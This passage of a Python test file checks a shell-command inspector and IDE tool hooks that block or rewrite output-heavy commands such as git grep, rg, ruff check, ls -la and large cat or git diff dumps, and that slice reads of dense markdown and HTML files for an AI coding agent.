            "streak": 46,
        },
        audit_log_path=audit_log,
    )
    assert "streak=46" in (res_46.get("marathonCheckpoint") or "")

    res_47 = run_ide_post_tool_hook(
        {
            "hook_event_name": "PostToolUse",
            "session_id": "cc-fastpost-46",
            "tool_name": "Bash",
            "tool_input": {"command": "ls"},
            "streak": 47,
        },
        audit_log_path=audit_log,
    )
    assert not res_47.get("marathonCheckpoint")


def test_v19_lever2_shell_pre_exec_bounds_git_grep_ruff_ls_and_dense_cat(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Lever 2: git grep, standalone/multi-target ruff check, live ls -la, and >16KB dense cat dumps are bounded."""
    from whole_body_compute.organs.immune_shell import inspect_shell_command_bloat

    monkeypatch.delenv("PYTEST_CURRENT_TEST", raising=False)

    # 1. git grep auto-heals with --max-count=20 immediately after `grep` + | head -n 80
    res_gg = inspect_shell_command_bloat('git grep -n "savings" src/whole_body_compute/')
    assert res_gg["blocked"] is True
    assert res_gg["category"] == "unbounded_search"
    assert res_gg.get("auto_heal_cmd") == 'git grep --max-count=20 -n "savings" src/whole_body_compute/ | head -n 80'
    assert inspect_shell_command_bloat('git grep -l "savings" src/')["blocked"] is False

    # 2. Standalone / multi-target ruff check auto-heals with --output-format=concise
    res_ruff = inspect_shell_command_bloat("uv run ruff check src/a.py src/b.py")
    assert res_ruff["blocked"] is True
    assert res_ruff["category"] == "lint_flood"
    assert res_ruff.get("auto_heal_cmd") == "uv run ruff check --output-format=concise src/a.py src/b.py"
    assert inspect_shell_command_bloat("uv run ruff check --output-format=concise src/a.py")["blocked"] is False

    # 3. Live ls -la auto-heals with | head -n 80; bounded or -d stays allowed
    res_ls = inspect_shell_command_bloat("ls -la")
    assert res_ls["blocked"] is True
    assert res_ls["category"] == "directory_crawl"
    assert res_ls.get("auto_heal_cmd") == "ls -la | head -n 80"
    assert inspect_shell_command_bloat("ls -la | head -n 20")["blocked"] is False
    assert inspect_shell_command_bloat("ls -d .")["blocked"] is False

    # 4. Dense >16KB file (<400 lines) dumped via cat is blocked
    dense_md = tmp_path / "dense_notes.md"
    dense_md.write_text("\n".join(f"## Section {i}\n" + ("x" * 180) for i in range(120)), encoding="utf-8")
    res_cat = inspect_shell_command_bloat(f"cat {dense_md}")
    assert res_cat["blocked"] is True
    assert res_cat["category"] == "unbounded_dump"


def test_v19_lever3_antigravity_dense_markdown_byte_slice_and_local_scout_offload(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Lever 3: Dense >24KB markdown (<400L) auto-slices with byte cap + Antigravity warm local_scout steer & PostToolUse credit."""
    from whole_body_compute.organs.immune import run_ide_post_tool_hook, run_ide_pre_tool_hook

    monkeypatch.delenv("PYTEST_CURRENT_TEST", raising=False)
    monkeypatch.delenv("WBC_TESTING", raising=False)
    monkeypatch.delenv("VOICEFI_TESTING", raising=False)
    monkeypatch.setenv("WBC_BBB_STREAK_PATH", str(tmp_path / "streak.json"))
    monkeypatch.setattr("whole_body_compute.shield.is_scout_warm", lambda: True)

    dense_doc = tmp_path / "ROADMAP_BIG.md"
    dense_doc.write_text(
        "\n".join(f"### Item {i}\n" + ("bullet detail text " * 12) for i in range(140)),
        encoding="utf-8",
    )
    assert dense_doc.stat().st_size > 24_576
    assert len(dense_doc.read_text(encoding="utf-8").splitlines()) < 400

    # 1. Dense >24KB markdown (<400L) triggers monster-markdown section map + warm local_scout steer
    res_pre = run_ide_pre_tool_hook(
        {
            "hook_event_name": "PreToolUse",
            "tool_name": "read_file",
            "tool_input": {"Path": str(dense_doc)},
            "conversation_id": "agy-dense-md",
        },
        audit_log_path=tmp_path / "audit.jsonl",
    )
    assert res_pre.get("decision") == "deny"
    assert "local_scout" in str(res_pre.get("reason") or "")

    # 2. Dense >24KB HTML (<250L) auto-slices with <=12KB byte cap + warm local_scout steer
    dense_html = tmp_path / "wbc_receipt_big.html"
    dense_html.write_text(
        "\n".join(f"<div id='row-{i}'>" + ("telemetry cell " * 14) + "</div>" for i in range(140)),
        encoding="utf-8",
    )
    assert dense_html.stat().st_size > 24_576
    res_html = run_ide_pre_tool_hook(
        {
            "hook_event_name": "PreToolUse",
            "tool_name": "read_file",
            "tool_input": {"Path": str(dense_html)},
            "conversation_id": "agy-dense-html",
        },
        audit_log_path=tmp_path / "audit.jsonl",
    )
    assert res_html.get("decision") == "allow"
    overwrite = res_html.get("updatedInput") or res_html.get("overwrite_args") or {}
    assert overwrite.get("StartLine") == 1
    assert isinstance(overwrite.get("EndLine"), int) and overwrite["EndLine"] < 140
    eph = str(res_html.get("ephemeralMessage") or res_html.get("reason") or "")
    assert "local_scout" in eph

    res_post = run_ide_post_tool_hook(
        {
            "hook_event_name": "PostToolUse",
            "session_id": "agy-dense-md",
            "tool_name": "mcp_whole-body-compute-plugin_local_agents_local_scout",
            "tool_input": {"path": str(dense_doc), "question": "summarize"},
            "tool_response": "summary digest",
        },
        audit_log_path=tmp_path / "audit.jsonl",
    )
    assert res_post.get("siliconOffloadRecorded") is True
    assert int(res_post.get("dailySiliconOffloads") or 0) >= 1


def test_cd_then_git_diff_file_target_not_false_blocked(tmp_path: Path) -> None:
    """`cd <repo> && git diff <file>` must resolve against cd_dir and recognize common extensions/prefixes."""
    repo = tmp_path / "mobile_repo"
    (repo / "custom_dir").mkdir(parents=True)
    (repo / "custom_dir" / "Makefile").write_text("all:\n\techo ok\n", encoding="utf-8")

    # 1. Existing file without extension resolved via cd_dir
    res_cd_exists = inspect_shell_command_bloat(f'cd "{repo}" && git diff custom_dir/Makefile')
    assert res_cd_exists["blocked"] is False

    # 2. Common mobile/app extensions and prefixes (.kts, .kt, .swift, app/)
    for cmd in (
        f'cd "{repo}" && git diff app/build.gradle.kts',
        f'cd "{repo}" && git diff MainActivity.kt',
        f'cd "{repo}" && git diff ios/AppDelegate.swift',
        f'cd "{repo}" && git diff HEAD -- custom_dir/Makefile',
    ):
        res = inspect_shell_command_bloat(cmd)
        assert res["blocked"] is False, f"Unexpectedly blocked: {cmd} -> {res}"

    # 3. Unbounded ref diff without file target is still blocked
    res_ref = inspect_shell_command_bloat(f'cd "{repo}" && git diff HEAD~1')
    assert res_ref["blocked"] is True
    assert res_ref["category"] == "git_diff_flood"


def test_rg_quoted_regex_pipe_not_corrupted() -> None:
    """Quoted regex alternation pipes in `rg` must not be split or padded with spaces."""
    res = inspect_shell_command_bloat('rg -n -i "(neon|carbon|hydrogen)" src/')
    assert res["blocked"] is True
    assert res["category"] == "unbounded_search"
    healed = res["auto_heal_cmd"]
    assert '"(neon|carbon|hydrogen)"' in healed
    assert " | " not in healed

    # Mixed quotes (apostrophe inside double quotes) must also stay intact
    res_mixed = inspect_shell_command_bloat('rg -n "don\'t|stop" src/')
    assert res_mixed["blocked"] is True
    assert '"don\'t|stop"' in res_mixed["auto_heal_cmd"]

    # Real downstream pipe is preserved while inner regex pipe stays intact
    res_piped = inspect_shell_command_bloat('rg -n "(neon|carbon)" src/ | sort')
    assert res_piped["blocked"] is True
    assert '"(neon|carbon)"' in res_piped["auto_heal_cmd"]
    assert res_piped["auto_heal_cmd"].endswith("| sort")
